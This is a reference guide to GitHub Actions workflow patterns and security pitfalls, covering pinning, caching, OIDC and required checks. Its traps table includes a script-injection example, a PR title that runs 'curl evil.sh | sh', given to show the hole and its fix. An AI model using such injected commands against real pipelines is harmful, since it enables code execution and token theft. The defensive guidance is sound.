# GitHub Actions patterns

Working patterns and the traps that produce broken or insecure pipelines.

## Contents

- [Action versions and pinning](#action-versions-and-pinning)
- [Workflow skeleton](#workflow-skeleton)
- [Caching by ecosystem](#caching-by-ecosystem)
- [Service containers](#service-containers)
- [Matrices](#matrices)
- [Job dependencies and outputs](#job-dependencies-and-outputs)
- [Reusable workflows and composite actions](#reusable-workflows-and-composite-actions)
- [Environments and approvals](#environments-and-approvals)
- [OIDC to cloud providers](#oidc-to-cloud-providers)
- [Artifacts and reports](#artifacts-and-reports)
- [Path filters and required checks](#path-filters-and-required-checks)
- [Traps](#traps)
- [Debugging](#debugging)

## Action versions and pinning

**Verify current versions before writing a workflow** - action majors move:

```bash
gh api repos/actions/checkout/releases/latest --jq .tag_name
gh api repos/actions/setup-node/releases/latest --jq .tag_name
```

Pin third-party actions to a full commit SHA (a tag is mutable; a compromised tag runs attacker code with your token):

```bash
gh api repos/pnpm/action-setup/commits/v4 --jq .sha    # resolve tag -> SHA
```

```yaml
- uses: actions/checkout@v4                                    # official: major tag acceptable
- uses: pnpm/action-setup@fe02b34f77f8bc703788d5817da081398fad5dd2  # v4.0.0  <- third party: SHA + comment
```

Dependabot updates SHA pins and keeps the comment in sync when `.github/dependabot.yml` includes the `github-actions` ecosystem.

## Workflow skeleton

```yaml
name: CI

on:
  pull_request:
  push:
    branches: [main]

# least privilege at the top; widen per job only where needed
permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true          # NEVER on deploy/release workflows

env:
  NODE_VERSION: "22"

jobs:
  quality:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: ${{ env.NODE_VERSION }}
          cache: npm
      - run: npm ci
      - run: npm run lint
      - run: npx tsc --noEmit
```

`pull_request` + `push: branches: [main]` covers PRs and post-merge without double-running feature branches.

## Caching by ecosystem

Built into the setup actions - prefer it over hand-rolled `actions/cache`:

```yaml
- uses: actions/setup-node@v4
  with: { node-version: 22, cache: npm }        # npm | yarn | pnpm (needs pnpm installed first)
- uses: actions/setup-python@v5
  with: { python-version: "3.12", cache: pip }  # pip | pipenv | poetry
- uses: actions/setup-go@v5
  with: { go-version-file: go.mod }             # module + build cache on by default
- uses: actions/setup-java@v4
  with: { distribution: temurin, java-version: 21, cache: maven }
- uses: ruby/setup-ruby@v1
  with: { bundler-cache: true }
```

pnpm needs its own setup first:

```yaml
- uses: pnpm/action-setup@v4          # pin to SHA in real use
  with: { version: 9 }
- uses: actions/setup-node@v4
  with: { node-version: 22, cache: pnpm }
- run: pnpm install --frozen-lockfile
```

uv:

```yaml
- uses: astral-sh/setup-uv@v5
  with: { enable-cache: true, cache-dependency-glob: "uv.lock" }
- run: uv sync --frozen
```

Rust and custom caches:

```yaml
- uses: Swatinem/rust-cache@v2                  # handles target/ and registry correctly
- uses: actions/cache@v4
  with:
    path: ~/.cache/ms-playwright
    key: pw-${{ runner.os }}-${{ hashFiles('**/package-lock.json') }}
```

Cache rules: key on the lockfile hash, add `restore-keys` for partial hits, never cache `node_modules` across different lockfiles, never cache build output that must be reproducible, and never cache anything secret. Caches are scoped per branch with fallback to the default branch - a cache poisoned on a PR branch cannot reach main, but do not rely on that as a security boundary.

## Service containers

```yaml
jobs:
  test:
    runs-on: ubuntu-latest
    services:
      postgres:
        image: postgres:16-alpine
        env:
          POSTGRES_PASSWORD: postgres
          POSTGRES_DB: app_test
        ports: ["5432:5432"]
        options: >-
          --health-cmd "pg_isready -U postgres"
          --health-interval 10s --health-timeout 5s --health-retries 5
      redis:
        image: redis:7-alpine
        ports: ["6379:6379"]
        options: >-
          --health-cmd "redis-cli ping" --health-interval 10s --health-retries 5
    env:
      DATABASE_URL: postgres://postgres:postgres@localhost:5432/app_test
      REDIS_URL: redis://localhost:6379
    steps:
      - uses: actions/checkout@v4
      # ... setup ...
      - run: npx prisma migrate deploy
      - run: npm test
```

Health checks are mandatory - without them tests race the container's startup and flake. If the job itself runs in a container, address services by name (`postgres:5432`) instead of `localhost`.

## Matrices

```yaml
strategy:
  fail-fast: false            # see every failure, not just the first
  matrix:
    node: [20, 22, 24]
    os: [ubuntu-latest]
    include:
      - node: 22
        os: windows-latest    # add one targeted combination
    exclude:
      - node: 20
        os: windows-latest
```

Matrix only what the project supports. Use `fail-fast: true` for expensive matrices where any failure means stop. Dynamic matrices come from a prior job's output:

```yaml
jobs:
  discover:
    outputs:
      pkgs: ${{ steps.list.outputs.pkgs }}
    steps:
      - id: list
        run: echo "pkgs=$(ls packages | jq -Rsc 'split(\"\n\")[:-1]')" >> "$GITHUB_OUTPUT"
  build:
    needs: discover
    strategy:
      matrix:
        pkg: ${{ fromJSON(needs.discover.outputs.pkgs) }}
```

## Job dependencies and outputs

```yaml
jobs:
  build:
    outputs:
      version: ${{ steps.meta.outputs.version }}
    steps:
      - id: meta
        run: echo "version=$(jq -r .version package.json)" >> "$GITHUB_OUTPUT"
  deploy:
    needs: [build, test]
    if: github.ref == 'refs/heads/main' && github.event_name == 'push'
    steps:
      - run: echo "deploying ${{ needs.build.outputs.version }}"
```

`if: always()`, `if: failure()`, `if: cancelled()` control post-steps. An aggregator gate for branch protection:

```yaml
  ci:                                  # this is the single required check
    if: always()
    needs: [lint, test, build]
    runs-on: ubuntu-latest
    steps:
      - if: contains(needs.*.result, 'failure') || contains(needs.*.result, 'cancelled')
        run: exit 1
```

## Reusable workflows and composite actions

Reusable workflow (`.github/workflows/reusable-node.yml`):

```yaml
on:
  workflow_call:
    inputs:
      node-version: { type: string, default: "22" }
    secrets:
      NPM_TOKEN: { required: false }
```

Called with `uses: ./.github/workflows/reusable-node.yml` or `owner/repo/.github/workflows/x.yml@sha`. Reusable workflows get their own `permissions`, and secrets must be passed explicitly (`secrets: inherit` passes everything - prefer naming them).

Composite action (`.github/actions/setup/action.yml`) for repeated *steps* inside a job:

```yaml
runs:
  using: composite
  steps:
    - uses: actions/setup-node@v4
      with: { node-version: ${{ inputs.node-version }}, cache: pnpm }
    - run: pnpm install --frozen-lockfile
      shell: bash          # required in composite actions
```

Use a composite action for step sequences, a reusable workflow for whole jobs.

## Environments and approvals

```yaml
jobs:
  deploy-prod:
    environment:
      name: production
      url: https://example.com
    concurrency:
      group: deploy-production        # no cancel-in-progress on deploys
```

Environments give: required reviewers, wait timers, branch restrictions, and environment-scoped secrets. Production credentials belong in an environment, not in repo-level secrets - that way a workflow on a random branch cannot read them.

## OIDC to cloud providers

Short-lived credentials, no stored keys. Requires `permissions: id-token: write`.

```yaml
permissions:
  id-token: write
  contents: read

# AWS
- uses: aws-actions/configure-aws-credentials@v4
  with:
    role-to-assume: arn:aws:iam::123456789012:role/github-deploy
    aws-region: us-east-1

# GCP
- uses: google-github-actions/auth@v2
  with:
    workload_identity_provider: projects/123/locations/global/workloadIdentityPools/gh/providers/gh
    service_account: deployer@project.iam.gserviceaccount.com

# Azure
- uses: azure/login@v2
  with:
    client-id: ${{ vars.AZURE_CLIENT_ID }}
    tenant-id: ${{ vars.AZURE_TENANT_ID }}
    subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}
```

Critical: the cloud-side trust policy must restrict `sub` to the exact repo **and** ref/environment. A policy matching `repo:org/*:*` lets any repo in the org assume the role:

```json
"StringLike": { "token.actions.githubusercontent.com:sub": "repo:org/repo:ref:refs/heads/main" }
```

Prefer `environment:production` in the subject claim so only approved deploy jobs can assume it.

## Artifacts and reports

```yaml
- uses: actions/upload-artifact@v4
  if: always()                       # upload on failure too - that is when you need them
  with:
    name: playwright-report
    path: playwright-report/
    retention-days: 7

- name: Summary
  run: |
    echo "### Test results" >> "$GITHUB_STEP_SUMMARY"
    echo "- ${{ steps.test.outputs.passed }} passed" >> "$GITHUB_STEP_SUMMARY"
```

Coverage: upload to Codecov with OIDC or a token, or post a PR comment with a maintained action. Do not upload artifacts containing secrets or customer data.

## Path filters and required checks

```yaml
on:
  pull_request:
    paths-ignore: ["docs/**", "**/*.md"]
```

Trap: if `ci` is a required status check and a PR only touches `docs/`, the check never runs and the PR can never merge. Fixes: use the aggregator-gate pattern above (it always runs), or filter inside jobs with `dorny/paths-filter` rather than at the workflow trigger.

## Traps

| Trap | Consequence | Fix |
|---|---|---|
| `pull_request_target` with a checkout of the PR head | Untrusted code runs **with write token and secrets** - full repo compromise | Use `pull_request`; if you need `pull_request_target`, never check out PR code, or split into a privileged follow-up workflow |
| `${{ github.event.pull_request.title }}` inside `run:` | Script injection - a PR title of `"; curl evil.sh \| sh; #` executes | Pass through `env:` and reference `"$TITLE"` in the shell |
| Default `permissions: write-all` (legacy repos) | Any compromised action can push code | `permissions: contents: read` at workflow level; set org default to read |
| Unpinned third-party action | Tag repoint = supply chain compromise | SHA pin + Dependabot |
| `cancel-in-progress` on a deploy workflow | Half-finished deploys | Concurrency without cancellation for deploys |
| Self-hosted runner on public repo `pull_request` | Arbitrary code on your infrastructure | Never; use ephemeral runners at minimum |
| Secrets in `run: echo ${{ secrets.X }}` | Logged (masking is best-effort, not guaranteed for transformed values) | Never echo; pass via `env:` |
| `actions/checkout` with `persist-credentials: true` (default) | Token stays in `.git/config` for later steps to steal | `persist-credentials: false` unless pushing |
| No `timeout-minutes` | A hung job burns 6 hours of minutes | Set 10-20 on every job |
| `npm install` instead of `npm ci` | Non-reproducible builds, lockfile drift | Always the frozen-lockfile variant |
| Fork PRs cannot read secrets | Jobs that need secrets fail confusingly on forks | Guard with `if: github.event.pull_request.head.repo.full_name == github.repository` |
| Reusable workflow inheriting all secrets | Over-broad exposure | Pass named secrets explicitly |
| `GITHUB_TOKEN` pushes do not trigger other workflows | Release commits do not run CI | Use a PAT/app token deliberately, or `workflow_dispatch` |

## Debugging

```bash
gh run list --limit 10
gh run view <run-id> --log-failed          # only the failing steps
gh run watch                               # live
gh run rerun <run-id> --failed --debug     # re-run with debug logging
act -j test                                # local run (approximate; nektos/act)
```

Enable step debug logs by setting the repo secret `ACTIONS_STEP_DEBUG=true`. For "works locally, fails in CI": compare Node/Python version, env vars, file case sensitivity (Linux runners are case-sensitive, macOS/Windows are not), missing `.env`, and timezone/locale.
